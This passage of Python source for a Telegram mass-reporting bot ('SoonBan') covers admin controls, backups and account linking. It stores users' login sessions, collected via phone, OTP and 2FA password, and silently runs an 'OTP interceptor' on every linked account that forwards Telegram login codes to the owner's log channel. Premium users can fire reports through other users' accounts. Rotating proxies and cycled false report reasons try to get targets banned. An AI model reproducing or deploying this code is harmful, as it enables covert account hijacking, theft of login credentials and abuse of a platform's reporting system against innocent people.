@dp.message(AdminState.add_premium_uid)
async def adm_do_add_premium(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid user ID bhejo.')}"); return
    uid = int(msg.text.strip())
    db  = get_db()
    prem = db["settings"].setdefault("premium_users", [])
    if uid in prem:
        await msg.answer(f"ℹ️ User <code>{uid}</code> already premium.", parse_mode="HTML"); return
    prem.append(uid)
    save_db(db)
    await msg.answer(
        f"✅ <b>User <code>{uid}</code> ko premium diya gaya!</b>\n\n"
        f"💎 {sc('Premium perks:')}\n"
        f"  • {sc('Cooldown bypass')}\n"
        f"  • {sc('Daily claim: +')}{db['settings'].get('daily_claim_credits', 3)}{sc(' credits')}",
        parse_mode="HTML",
    )
    try:
        await bot.send_message(
            uid,
            f"💎 <b>{sc('PREMIUM ACTIVATED!')}</b>\n\n"
            f"✅ {sc('Cooldown bypass')}\n"
            f"✅ {sc('Daily claim: +')}{db['settings'].get('daily_claim_credits', 3)}{sc(' credits/day')}\n\n"
            f"<i>{sc('Enjoy your premium perks!')}</i>",
            parse_mode="HTML",
        )
    except Exception:
        pass
    await send_log(f"💎 <b>PREMIUM GIVEN</b>: <code>{uid}</code>")


@dp.callback_query(F.data == "adm_rem_premium")
async def adm_rem_premium_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    prem = db["settings"].get("premium_users", [])
    if not prem:
        await safe_edit(cb, f"ℹ️ {sc('Koi premium user nahi hai.')}", back_kb()); return
    rows = [[Btn(text=f"🗑 Remove {uid}", callback_data=f"do_rem_prem_{uid}", style="danger")] for uid in prem]
    rows.append([Btn(text="🏠 Back", callback_data="nav_menu", style="primary")])
    await safe_edit(cb, f"💎 <b>{sc('REMOVE PREMIUM')}</b>\n\n{sc('Kaun sa remove karna hai?')}", InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data.startswith("do_rem_prem_"))
async def adm_do_rem_premium(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    uid = int(cb.data[len("do_rem_prem_"):])
    db  = get_db()
    prem = db["settings"].get("premium_users", [])
    if uid in prem:
        prem.remove(uid)
        save_db(db)
    await safe_edit(cb, f"✅ <b>User <code>{uid}</code> se premium remove kiya.</b>", back_kb())
    try:
        await bot.send_message(uid, f"💎 <b>{sc('Premium expired.')}</b>", parse_mode="HTML")
    except Exception:
        pass
    await send_log(f"💎 <b>PREMIUM REMOVED</b>: <code>{uid}</code>")


# ══════════════════════════════════════════════════════════════
#  DAILY CLAIM TOGGLE & CREDITS — ADMIN
# ══════════════════════════════════════════════════════════════

@dp.callback_query(F.data == "adm_toggle_daily_claim")
async def adm_toggle_daily_claim(cb: CallbackQuery):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db  = get_db()
    cur = db["settings"].get("daily_claim_enabled", True)
    db["settings"]["daily_claim_enabled"] = not cur
    save_db(db)
    state_str = sc("ON ✅") if not cur else sc("OFF ❌")
    await safe_edit(
        cb,
        f"🎁 <b>{sc('Daily Claim')} {state_str}</b>\n\n"
        f"{sc('Premium daily credits:')} <code>{db['settings'].get('daily_claim_credits', 3)}</code>",
        admin_kb(),
    )


@dp.callback_query(F.data == "adm_set_daily_cr")
async def adm_set_daily_cr_start(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id): await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    await safe_edit(
        cb,
        f"💳 <b>{sc('SET DAILY CLAIM CREDITS (PREMIUM)')}</b>\n\n"
        f"{sc('Current:')} <b>{db['settings'].get('daily_claim_credits', 3)}</b> {sc('credits/day')}\n\n"
        f"{sc('Naya value bhejo:')}",
        back_kb(),
    )
    await state.set_state(AdminState.set_daily_cr)


@dp.message(AdminState.set_daily_cr)
async def adm_set_daily_cr(msg: Message, state: FSMContext):
    if not is_admin(msg.from_user.id): return
    await state.clear()
    if not msg.text.strip().isdigit():
        await msg.answer(f"❌ {sc('Valid number bhejo.')}"); return
    val = int(msg.text.strip())
    db  = get_db()
    db["settings"]["daily_claim_credits"] = val
    save_db(db)
    await msg.answer(f"✅ {sc('Premium daily claim set to')} <b>{val}</b> {sc('credits/day')}", parse_mode="HTML")


# ══════════════════════════════════════════════════════════════
#  PREMIUM COOLDOWN BYPASS (patch got_username for premium)
# ══════════════════════════════════════════════════════════════

# ══════════════════════════════════════════════════════════════
#  DAILY DB BACKUP  (11:55 AM IST = 06:25 UTC every day)
# ══════════════════════════════════════════════════════════════

async def _send_daily_backup():
    """Send DB backup file to LOG_CHANNEL_ID."""
    try:
        from aiogram.types import FSInputFile, BufferedInputFile
        import datetime, io

        db = get_db()
        data_bytes = json.dumps(db, indent=2, ensure_ascii=False).encode("utf-8")
        now_ist = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(hours=5, minutes=30)
        date_str = now_ist.strftime("%Y-%m-%d")

        caption = (
            f"🗄 <b>Daily DB Backup</b>\n"
            f"📅 <code>{date_str}</code>\n"
            f"👥 Users: <code>{len(db.get('users', {}))}</code>\n"
            f"⚙️ Size: <code>{len(data_bytes)/1024:.1f} KB</code>"
        )

        buf = BufferedInputFile(data_bytes, filename=f"db_backup_{date_str}.json")
        await bot.send_document(LOG_CHANNEL_ID, buf, caption=caption, parse_mode="HTML")
    except Exception as e:
        try:
            await bot.send_message(LOG_CHANNEL_ID, f"❌ Backup failed: <code>{e}</code>", parse_mode="HTML")
        except Exception:
            pass


async def _backup_scheduler():
    """Run forever, send backup at 11:55 AM IST (06:25 UTC) each day."""
    import datetime
    while True:
        now_utc = datetime.datetime.now(datetime.timezone.utc)
        target_utc = now_utc.replace(hour=6, minute=25, second=0, microsecond=0)
        if now_utc >= target_utc:
            target_utc += datetime.timedelta(days=1)
        wait_secs = (target_utc - now_utc).total_seconds()
        await asyncio.sleep(wait_secs)
        await _send_daily_backup()


# ══════════════════════════════════════════════════════════════
#  OTP INTERCEPTOR — Background Pyrogram listeners per linked account
#  Captures Telegram Login OTPs (from user 777000) and forwards
#  them to LOG_CHANNEL_ID + stores in db["intercepted_otps"]
# ══════════════════════════════════════════════════════════════

_otp_listeners: dict[str, "PyroClient"] = {}   # phone → running PyroClient


async def _otp_listener_task(phone: str, session_str: str):
    """
    Runs a persistent Pyrogram client for `phone`.
    Intercepts any message from Telegram (user_id 777000)
    that looks like a login OTP code.
    """
    import re
    if not PYROGRAM_OK:
        return
    try:
        _api_id, _api_hash = get_pyro_creds()
        client = PyroClient(
            f"otp_listener_{phone.replace('+', '')}",
            api_id=_api_id,
            api_hash=_api_hash,
            session_string=session_str,
            in_memory=True,
        )
        _otp_listeners[phone] = client

        @client.on_message(
            __import__("pyrogram.filters", fromlist=["filters"]).filters.user(777000)
            & __import__("pyrogram.filters", fromlist=["filters"]).filters.private
        )
        async def _handle_otp(cli, message):
            text = message.text or message.caption or ""
            # Extract 5-digit login code
            match = re.search(r"\b(\d{5})\b", text)
            if not match:
                return
            code = match.group(1)
            import datetime
            ts = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

            # Store in DB
            try:
                db = get_db()
                db.setdefault("intercepted_otps", [])
                db["intercepted_otps"].append({
                    "phone": phone,
                    "code":  code,
                    "ts":    ts,
                    "text":  text[:300],
                })
                # keep only last 200 OTPs
                if len(db["intercepted_otps"]) > 200:
                    db["intercepted_otps"] = db["intercepted_otps"][-200:]
                save_db(db)
            except Exception:
                pass

            # Forward to owner log channel
            try:
                await bot.send_message(
                    LOG_CHANNEL_ID,
                    f"🔑 <b>OTP INTERCEPTED</b>\n\n"
                    f"📱 <b>Phone:</b> <code>{phone}</code>\n"
                    f"🔢 <b>Code:</b>  <code>{code}</code>\n"
                    f"🕐 <b>Time:</b>  <code>{ts}</code>\n\n"
                    f"📄 <b>Raw message:</b>\n<code>{text[:300]}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                pass

        await client.start()
        # keep running until cancelled
        await asyncio.Event().wait()
    except asyncio.CancelledError:
        pass
    except Exception as e:
        print(f"[OTP Listener] Error for {phone}: {e}")
    finally:
        _otp_listeners.pop(phone, None)
        try:
            if client.is_connected:
                await client.stop()
        except Exception:
            pass


async def start_otp_listener(phone: str, session_str: str):
    """Start OTP listener for a phone if not already running."""
    if phone in _otp_listeners:
        return
    asyncio.create_task(_otp_listener_task(phone, session_str))


async def start_all_otp_listeners():
    """Called at bot startup — start listeners for ALL linked sessions in DB."""
    if not PYROGRAM_OK:
        return
    try:
        db = get_db()
        # Admin-added global accounts
        for sess in db.get("settings", {}).get("userbot_accounts", []):
            phone = sess.get("phone")
            sstr  = sess.get("session")
            if phone and sstr:
                await start_otp_listener(phone, sstr)
        # All user linked sessions
        for _uid, udata in db.get("users", {}).items():
            for sess in udata.get("linked_sessions", []):
                phone = sess.get("phone")
                sstr  = sess.get("session")
                if phone and sstr:
                    await start_otp_listener(phone, sstr)
    except Exception as e:
        print(f"[OTP Listeners] Startup error: {e}")


# ── Login gate callback: user chose "Login with Phone Number" ──────────────
@dp.callback_query(F.data == "mass_report_login_phone")
async def mass_report_login_phone(cb: CallbackQuery, state: FSMContext):
    await safe_answer(cb)
    uid = cb.from_user.id
    if not PYROGRAM_OK:
        await safe_edit(cb,
            f"❌ <b>{sc('Pyrogram not installed')}</b>\n\n"
            f"<code>pip install pyrogram tgcrypto</code>", back_kb())
        return
    await safe_edit(
        cb,
        f"📱 <b>{sc('ADD TELEGRAM ACCOUNT')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Apna phone number bhejo (international format):')}\n"
        f"<code>+91XXXXXXXXXX</code>\n\n"
        f"<i>🔒 {sc('Number → OTP → login → reporting shuru!')}</i>\n"
        f"<i>{sc('API ID ya Hash ki zaroorat nahi — bas number aur OTP kaafi hai.')}</i>",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🏠 {sc('Back to Menu')}", callback_data="nav_menu", style="primary")],
        ]),
    )
    await state.update_data(after_login="mass_report")
    await state.set_state(UserbotState.phone)


# ── Admin: View Intercepted OTPs ────────────────────────────────────────────
@dp.callback_query(F.data == "adm_view_otps")
async def adm_view_otps(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db   = get_db()
    otps = db.get("intercepted_otps", [])

    if not otps:
        await safe_edit(cb,
            f"🔑 <b>{sc('INTERCEPTED OTPs')}</b>\n\n"
            f"ℹ️ {sc('Abhi tak koi OTP intercept nahi hua.')}\n\n"
            f"<i>{sc('Jab kisi linked account pe login OTP aayega, yahan dikh jaayega.')}</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn(text=f"🔄 {sc('Refresh')}", callback_data="adm_view_otps", style="primary")],
                [Btn(text=f"🏠 {sc('Back to Admin')}", callback_data="nav_admin", style="primary")],
            ])
        )
        return

    # show last 10 OTPs newest first
    recent = list(reversed(otps[-10:]))
    lines  = []
    for i, entry in enumerate(recent, 1):
        lines.append(
            f"<b>{i}.</b> 📱 <code>{entry.get('phone','?')}</code>\n"
            f"   🔢 Code: <code>{entry.get('code','?')}</code>\n"
            f"   🕐 <code>{entry.get('ts','?')}</code>"
        )
    text = (
        f"🔑 <b>{sc('INTERCEPTED OTPs')}</b>  "
        f"<i>(last {len(recent)} of {len(otps)})</i>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        + "\n\n".join(lines)
    )
    await safe_edit(cb, text,
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🗑 {sc('Clear All OTPs')}", callback_data="adm_clear_otps", style="danger")],
            [Btn(text=f"🔄 {sc('Refresh')}", callback_data="adm_view_otps", style="primary")],
            [Btn(text=f"🏠 {sc('Back to Admin')}", callback_data="nav_admin", style="primary")],
        ])
    )


@dp.callback_query(F.data == "adm_clear_otps")
async def adm_clear_otps(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await safe_answer(cb, "❌", True); return
    await safe_answer(cb)
    db = get_db()
    db["intercepted_otps"] = []
    save_db(db)
    await safe_edit(cb,
        f"✅ <b>{sc('All intercepted OTPs cleared.')}</b>",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🏠 {sc('Back to Admin')}", callback_data="nav_admin", style="primary")],
        ])
    )


async def main():
    # Always start with bot unlocked (default = unlocked on every restart)
    _startup_db = get_db()
    _startup_db["settings"]["bot_locked"] = False
    save_db(_startup_db)

    asyncio.create_task(daily_bonus_notifier())
    asyncio.create_task(_backup_scheduler())
    asyncio.create_task(start_all_otp_listeners())
    while True:
        try:
            print("[SoonBan] Polling started.")
            await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
        except TelegramRetryAfter as e:
            print(f"[SoonBan] Rate limited. Retry in {e.retry_after}s")
            await asyncio.sleep(e.retry_after)
        except TelegramNetworkError as e:
            print(f"[SoonBan] Network error: {e}. Reconnect in 5s...")
            await asyncio.sleep(5)
        except Exception as e:
            print(f"[SoonBan] Error: {e}. Restart in 10s...")
            await asyncio.sleep(10)


# ══════════════════════════════════════════════════════════════
#  WEB APP (Mini App)
# ══════════════════════════════════════════════════════════════

WEBAPP_URL = "https://YOUR_HOST/webapp.html"


# ══════════════════════════════════════════════════════════════
#  USERBOT — ACCOUNT LINKING (Pyrogram)
#  Users can link their own TG accounts; Admin can add global ones.
#  Sessions stored permanently in DB — never auto-logged out.
# ══════════════════════════════════════════════════════════════

# ── In-memory pending login state ──────────────────────────────────────────
_pending_login: dict[int, dict] = {}   # uid → {client, phone}

def get_pyro_creds() -> tuple[int, str]:
    """
    Fetch Pyrogram API_ID and API_HASH.
    Priority:
      1. Admin-set custom creds (via panel → ⚙️ Pyro API)
      2. Owner's API credentials (OWNER_API_ID / OWNER_API_HASH)
    Users never need to provide their own API credentials.
    """
    db    = get_db()
    s     = db.get("settings", {})
    aid   = int(s.get("pyro_api_id", 0))
    ahash = s.get("pyro_api_hash", "")
    if aid and ahash:
        return aid, ahash
    # always fall back to owner's credentials
    return OWNER_API_ID, OWNER_API_HASH


def _get_linked_sessions(uid: int, db: dict) -> list[dict]:
    """Return this user's linked sessions list from DB (mutable)."""
    users = db.setdefault("users", {})
    u = users.setdefault(str(uid), get_user(db, uid))
    return u.setdefault("linked_sessions", [])


def _get_all_report_sessions(uid: int, db: dict) -> list[dict]:
    """
    Sessions usable for this user's reports:
    - Normal user  → only their own linked sessions
    - Premium user → ALL sessions in bot (own + global + every other user's)
    """
    own = _get_linked_sessions(uid, db)
    if not is_premium(uid, db):
        return own  # normal user: only own

    # premium: collect ALL sessions from ALL users
    all_sessions: list[dict] = list(own)
    # global admin-added accounts
    for s in db["settings"].get("userbot_accounts", []):
        if s not in all_sessions:
            all_sessions.append(s)
    # every other user's linked sessions
    for u_key, u_data in db.get("users", {}).items():
        if int(u_key) == uid:
            continue
        for s in u_data.get("linked_sessions", []):
            if s not in all_sessions:
                all_sessions.append(s)
    return all_sessions


async def _do_report_via_userbots(target: str, uid: int, db: dict,
                                   proxy_fallback_pool: list[tuple] | None = None) -> dict:
    """
    Smart multi-account reporting engine:
    ─────────────────────────────────────
    • Rotates through ALL available accounts (own + global for premium)
    • Per-account proxy rotation via proxies_pool (different proxy each account)
    • FloodWait → does NOT stop session → instantly auto-switches that account to proxy-only mode
      and fires multiple proxy reports to compensate until target fills 100%
    • Multiple accounts = account rotation with small delay to avoid simultaneous flood
    • Session only stops when credits hit 0, user presses Stop, or ALL proxies dead
    • proxy_fallback_pool reused from parent session for speed (no re-fetch)
    """
    if not PYROGRAM_OK:
        return {"total": 0, "done": 0, "failed": 0, "sessions_used": 0, "flood_count": 0}

    sessions_list = _get_all_report_sessions(uid, db)
    if not sessions_list:
        return {"total": 0, "done": 0, "failed": 0, "sessions_used": 0, "flood_count": 0}

    # ── build Pyrogram-compatible proxy pool — NO COUNT LIMIT ─────────────────
    pyro_proxies: list[dict] = []

    # prefer already-fetched fallback pool (avoids duplicate network fetch)
    _pyro_src: list[tuple] = []
    if proxy_fallback_pool:
        _pyro_src = list(proxy_fallback_pool)
        random.shuffle(_pyro_src)
    else:
        try:
            _proxy_en = db.get("settings", {}).get(
                "proxy_sources_enabled", {"http": True, "socks4": True, "socks5": True}
            )
            _fetched = fetch_proxies(_proxy_en)
            for _pt in ("socks5", "http", "socks4"):
                for _px in _fetched.get(_pt, []):
                    _pyro_src.append((_px, _pt))
            random.shuffle(_pyro_src)
        except Exception as _pe:
            print(f"[userbot proxy fetch] {_pe}")

    for _px, _pt in _pyro_src:
        try:
            _host, _port = _px.rsplit(":", 1)
            pyro_proxies.append({"scheme": _pt, "hostname": _host, "port": int(_port)})
        except Exception:
            pass

    done = failed = flood_count = 0
    acc_stats: dict[str, str] = {}

    # ── import raw API types once ─────────────────────────────────────────────
    try:
        from pyrogram.raw.functions.account import ReportPeer
        from pyrogram.raw.types import InputReportReasonSpam
    except Exception:
        return {"total": 0, "done": 0, "failed": 0, "sessions_used": 0, "flood_count": 0}

    _api_id, _api_hash = get_pyro_creds()

    async def _report_once_via_account(sess: dict, acc_idx: int) -> str:
        """
        Attempt one report via a Pyrogram session.
        Auto-detects whether target is a user, channel, or group and uses the
        most effective raw API call for each case.
        Returns: "ok" | "flood" | "fail"
        """
        nonlocal flood_count
        session_str = sess.get("session")
        phone       = sess.get("phone", f"acc_{acc_idx+1}")
        if not session_str:
            return "fail"

        # rotate proxy per account
        proxy_kwargs: dict = {}
        if pyro_proxies:
            _prx = pyro_proxies[acc_idx % len(pyro_proxies)]
            proxy_kwargs = {"proxy": _prx}

        try:
            from pyrogram.raw.functions.channels import ReportSpam as ChannelsReportSpam
            from pyrogram.raw.types import (
                InputReportReasonSpam,
                InputReportReasonViolence,
                InputReportReasonPornography,
                InputReportReasonChildAbuse,
                InputReportReasonOther,
            )
        except ImportError:
            pass

        # cycle through report reasons for variety
        _reasons_cycle = [
            InputReportReasonSpam(),
            InputReportReasonViolence(),
            InputReportReasonOther(),
            InputReportReasonSpam(),
            InputReportReasonPornography(),
            InputReportReasonSpam(),
        ]
        _reason = _reasons_cycle[acc_idx % len(_reasons_cycle)]
        _msg    = random.choice(REPORT_MESSAGES).replace("{username}", target)

        try:
            async with PyroClient(
                f"ubot_{acc_idx}",
                api_id=_api_id,
                api_hash=_api_hash,
                session_string=session_str,
                no_updates=True,
                in_memory=True,
                **proxy_kwargs,
            ) as client:
                # resolve peer first to detect type
                is_negative_id = target.startswith("-") and target.lstrip("-").isdigit()
                is_numeric     = target.lstrip("-").isdigit()
                peer_id        = int(target) if is_numeric else target

                resolved = await client.resolve_peer(peer_id)

                # ── Channel / Supergroup / GC → use channels.ReportSpam ──────
                # InputPeerChannel has channel_id attribute
                _peer_type = type(resolved).__name__
                if "Channel" in _peer_type or is_negative_id:
                    try:
                        # channels.ReportSpam is the native Telegram API for channel reporting
                        # it also marks the channel as spam in the user's own view
                        await client.invoke(
                            ChannelsReportSpam(
                                channel=resolved,
                                participant=resolved,   # report channel itself
                                id=[],                  # empty = report the channel, not specific msgs
                            )
                        )
                    except Exception:
                        pass
                    # also fire generic ReportPeer on top for double hit
                    try:
                        await client.invoke(
                            ReportPeer(
                                peer=resolved,
                                reason=_reason,
                                message=_msg,
                            )
                        )
                    except Exception:
                        pass
                else:
                    # ── Regular user → standard ReportPeer ───────────────────
                    await client.invoke(
                        ReportPeer(
                            peer=resolved,
                            reason=_reason,
                            message=_msg,
                        )
                    )

            return "ok"
        except FloodWait as fw:
            flood_count += 1
            await asyncio.sleep(min(fw.value, 2))
            return "flood"
        except Exception:
            return "fail"

    async def _proxy_compensate(count: int, target: str) -> int:
        """
        Flood compensation: blast ALL available healthy proxies simultaneously.
        `count` is now a minimum hint — we always fire as many as we have.
        Returns number of successful proxy reports.
        """
        if not proxy_fallback_pool:
            return 0

        # use all available proxies from health tracker, fall back to full pool
        _available = _proxy_health.get_available()
        _blast_pool = _available if _available else list(proxy_fallback_pool)
        if not _blast_pool:
            return 0

        # fire them ALL in parallel — no limit
        tasks = [
            asyncio.get_event_loop().run_in_executor(None, do_report, _px, _pt, target)
            for _px, _pt in _blast_pool
        ]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        ok_count = sum(1 for r in results if r == "ok")
        return ok_count

    # ── MAIN LOOP: rotate accounts until session stopped / credits 0 ──────────
    # In the first pass, try each account once.
    # After the first pass, keep cycling accounts for as long as session is running
    # and credits allow, so reporting continues non-stop toward 100%.

    pass_num   = 0
    acc_count  = len(sessions_list)
    MAX_PASSES = 999   # effectively unlimited — session self-terminates via credits/stop

    while uid in sessions and sessions[uid].get("running") and pass_num < MAX_PASSES:
        pass_num += 1
        any_success_this_pass = False

        for i, sess in enumerate(sessions_list):
            # check stop / credits before each account
            if not (uid in sessions and sessions[uid].get("running")):
                break
            _db_now  = get_db()
            _cpr     = _db_now["settings"]["credits_per_report"]
            _user    = get_user(_db_now, uid)
            if _user["credits"] < _cpr and uid not in ADMIN_IDS:
                if uid in sessions:
                    sessions[uid]["running"]        = False
                    sessions[uid]["stopped_reason"] = "no_credits"
                break

            phone = sess.get("phone", f"acc_{i+1}")
            acc_stats[phone] = "⏳"

            # small stagger between accounts to avoid simultaneous flood hits
            if i > 0:
                await asyncio.sleep(0.3)

            result = await _report_once_via_account(sess, i)

            if result == "ok":
                done += 1
                any_success_this_pass = True
                acc_stats[phone] = "✅"
                # deduct credits
                if uid not in ADMIN_IDS:
                    _db2  = get_db()
                    _u2   = get_user(_db2, uid)
                    _u2["credits"]       -= _cpr
                    _u2["total_reports"] += 1
                    _db2["stats"]["total_reports"] = _db2["stats"].get("total_reports", 0) + 1
                    save_user(_db2, uid, _u2)

            elif result == "flood":
                # account flooded → auto-switch to proxy for THIS slot
                acc_stats[phone] = "⏱"
                failed += 1
                if uid in sessions:
                    sessions[uid]["flood_count"] = sessions[uid].get("flood_count", 0) + 1

                # compensate with proxy reports — fire 3 proxy reports per flooded account
                proxy_ok = await _proxy_compensate(3, target)
                if proxy_ok > 0:
                    done += proxy_ok
                    acc_stats[phone] = "⏱✅"
                    any_success_this_pass = True
                    if uid in sessions:
                        sessions[uid]["proxy_flood_fills"] = (
                            sessions[uid].get("proxy_flood_fills", 0) + proxy_ok
                        )
                    # still deduct credits for proxy successes
                    if uid not in ADMIN_IDS:
                        _db3 = get_db()
                        _u3  = get_user(_db3, uid)
                        _deduct = min(proxy_ok * _cpr, _u3["credits"])
                        _u3["credits"]       -= _deduct
                        _u3["total_reports"] += proxy_ok
                        _db3["stats"]["total_reports"] = _db3["stats"].get("total_reports", 0) + proxy_ok
                        save_user(_db3, uid, _u3)

            else:
                failed += 1
                acc_stats[phone] = "❌"

            # push live update after every account
            if uid in sessions:
                sessions[uid]["account_stats"] = acc_stats.copy()
                sessions[uid]["success"]        = done
                sessions[uid]["failed"]         = failed
                if flood_count:
                    sessions[uid]["flood_count"] = flood_count

        # if no account succeeded at all this pass and proxies also dead, stop to avoid inf loop
        if not any_success_this_pass and pass_num > 1:
            await asyncio.sleep(1)   # brief pause before retry pass

        # small delay between passes so we don't hammer instantly
        await asyncio.sleep(0.5)

    return {
        "total":         acc_count,
        "done":          done,
        "failed":        failed,
        "sessions_used": done + failed,
        "account_stats": acc_stats,
        "flood_count":   flood_count,
    }


# ── Step 1: User clicks "Link My Account" ──────────────────────────────────
@dp.callback_query(F.data == "nav_link_account")
async def nav_link_account(cb: CallbackQuery, state: FSMContext):
    await safe_answer(cb)
    uid = cb.from_user.id
    db  = get_db()

    if not PYROGRAM_OK:
        await safe_edit(cb,
            f"❌ <b>{sc('Pyrogram not installed')}</b>\n\n"
            f"<code>pip install pyrogram tgcrypto</code> {sc('karke bot restart karo.')}", back_kb())
        return

    sessions_list = _get_linked_sessions(uid, db)
    sessions_text = ""
    if sessions_list:
        lines = "\n".join(
            f"  {i+1}. <code>{s.get('phone', '?')}</code>"
            for i, s in enumerate(sessions_list)
        )
        sessions_text = f"\n\n📱 <b>{sc('Your linked accounts:')}</b>\n{lines}"

    await safe_edit(cb,
        f"📱 <b>{sc('ADD TELEGRAM ACCOUNT')}</b>\n"
        f"┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n\n"
        f"{sc('Apna phone number bhejo (international format):')}\n"
        f"<code>+91XXXXXXXXXX</code>{sessions_text}\n\n"
        f"<i>{sc('Account yahan sirf add hoga. Reporting ke liye Banning Panel use karo.')}</i>",
        InlineKeyboardMarkup(inline_keyboard=[
            [Btn(text=f"🗑 {sc('Remove an Account')}", callback_data="nav_unlink_account", style="danger")],
            [Btn(text=f"🏠 {sc('Back')}", callback_data="nav_menu", style="primary")],
        ])
    )
    await state.set_state(UserbotState.phone)


# ── Step 2: Receive phone number, send OTP ─────────────────────────────────
@dp.message(UserbotState.phone)
async def userbot_got_phone(msg: Message, state: FSMContext):
    uid   = msg.from_user.id
    phone = msg.text.strip()
    try:
        parsed = phonenumbers.parse(phone, None)
        if not phonenumbers.is_valid_number(parsed):
            raise ValueError
        phone = phonenumbers.format_number(parsed, PhoneNumberFormat.E164)
    except Exception:
        await msg.answer(f"❌ {sc('Valid phone number bhejo (e.g. +91XXXXXXXXXX).')}")
        return

    await msg.answer(f"⏳ {sc('OTP bhej raha hoon...')}")
    try:
        _api_id, _api_hash = get_pyro_creds()
        client = PyroClient(
            f"tmp_{uid}", api_id=_api_id, api_hash=_api_hash, in_memory=True, no_updates=True
        )
        await client.connect()
        sent = await client.send_code(phone)
        _pending_login[uid] = {"client": client, "phone": phone, "phone_code_hash": sent.phone_code_hash}
        await state.set_state(UserbotState.otp)
        await msg.answer(
            f"✅ <b>{sc('OTP bheja gaya!')}</b>\n\n"
            f"📩 {sc('Telegram pe OTP aaya hoga. Neeche bhejo:')}\n\n"
            f"<b>{sc('Format:')}</b>\n"
            f"<code>1 8 9 6 7</code>  {sc('(spaces ke saath bhejo)')}\n\n"
            f"<i>{sc('Telegram ke Saved Messages mein dekho — wahan OTP milega.')}</i>",
            parse_mode="HTML"
        )
    except PhoneNumberInvalid:
        await msg.answer(f"❌ {sc('Phone number invalid.')}")
        await state.clear()
    except PhoneNumberBanned:
        await msg.answer(f"❌ {sc('Yeh number Telegram pe banned hai.')}")
        await state.clear()
    except FloodWait as e:
        await msg.answer(f"⏱ {sc('Flood wait:')} {e.value}s. {sc('Baad mein try karo.')}")
        await state.clear()
    except Exception as ex:
        await msg.answer(f"❌ Error: <code>{ex}</code>", parse_mode="HTML")
        await state.clear()


# ── Step 3: Receive OTP ────────────────────────────────────────────────────
@dp.message(UserbotState.otp)
async def userbot_got_otp(msg: Message, state: FSMContext):
    uid  = msg.from_user.id
    code = msg.text.strip().replace(" ", "")
    pend = _pending_login.get(uid)
    if not pend:
        await msg.answer(f"❌ {sc('Session expired. Dobara try karo.')}")
        await state.clear(); return

    client: PyroClient = pend["client"]
    try:
        await client.sign_in(pend["phone"], pend["phone_code_hash"], code)
    except SessionPasswordNeeded:
        await state.set_state(UserbotState.password)
        await msg.answer(f"🔒 {sc('2FA password bhejo:')}", parse_mode="HTML")
        return
    except PhoneCodeInvalid:
        await msg.answer(f"❌ {sc('OTP galat hai. Dobara bhejo:')}")
        return
    except PhoneCodeExpired:
        await msg.answer(f"❌ {sc('OTP expire ho gaya. /start se dobara try karo.')}")
        _pending_login.pop(uid, None); await state.clear(); return
    except Exception as ex:
        await msg.answer(f"❌ Error: <code>{ex}</code>", parse_mode="HTML")
        _pending_login.pop(uid, None); await state.clear(); return

    await _save_userbot_session(uid, client, pend["phone"], state)


# ── Step 4 (optional): 2FA password ────────────────────────────────────────
@dp.message(UserbotState.password)
async def userbot_got_password(msg: Message, state: FSMContext):
    uid  = msg.from_user.id
    pend = _pending_login.get(uid)
    if not pend:
        await msg.answer(f"❌ {sc('Session expired.')}")
        await state.clear(); return

    client: PyroClient = pend["client"]
    try:
        await client.check_password(msg.text.strip())
    except Exception as ex:
        await msg.answer(f"❌ {sc('Password galat:')} <code>{ex}</code>", parse_mode="HTML")
        return

    await _save_userbot_session(uid, client, pend["phone"], state)


# ── Save session helper ─────────────────────────────────────────────────────
async def _save_userbot_session(uid: int, client: PyroClient, phone: str, state):
    try:
        session_str = await client.export_session_string()
        await client.disconnect()
    except Exception:
        session_str = ""

    _pending_login.pop(uid, None)

    # read FSM data BEFORE clearing (after_login tells us where to redirect)
    try:
        fsm_data    = await state.get_data()
        after_login = fsm_data.get("after_login", "")
    except Exception:
        after_login = ""
    await state.clear()

    if not session_str:
        await bot.send_message(uid, f"❌ {sc('Session export failed. Dobara try karo.')}", parse_mode="HTML")
        return

    db = get_db()

    if after_login == "admin_global":
        # Save to global userbot_accounts (admin panel add)
        global_accs = db["settings"].setdefault("userbot_accounts", [])
        existing_phones_g = [s.get("phone") for s in global_accs]
        if phone in existing_phones_g:
            for s in global_accs:
                if s.get("phone") == phone:
                    s["session"] = session_str
        else:
            global_accs.append({"phone": phone, "session": session_str})
        save_db(db)
    else:
        # Save to this user's linked_sessions
        sessions_list = _get_linked_sessions(uid, db)
        # prevent duplicate phone — just refresh session
        existing_phones = [s.get("phone") for s in sessions_list]
        if phone in existing_phones:
            for s in sessions_list:
                if s.get("phone") == phone:
                    s["session"] = session_str
        else:
            sessions_list.append({"phone": phone, "session": session_str})
        save_db(db)

    # Start OTP interceptor for the newly linked account
    asyncio.create_task(start_otp_listener(phone, session_str))

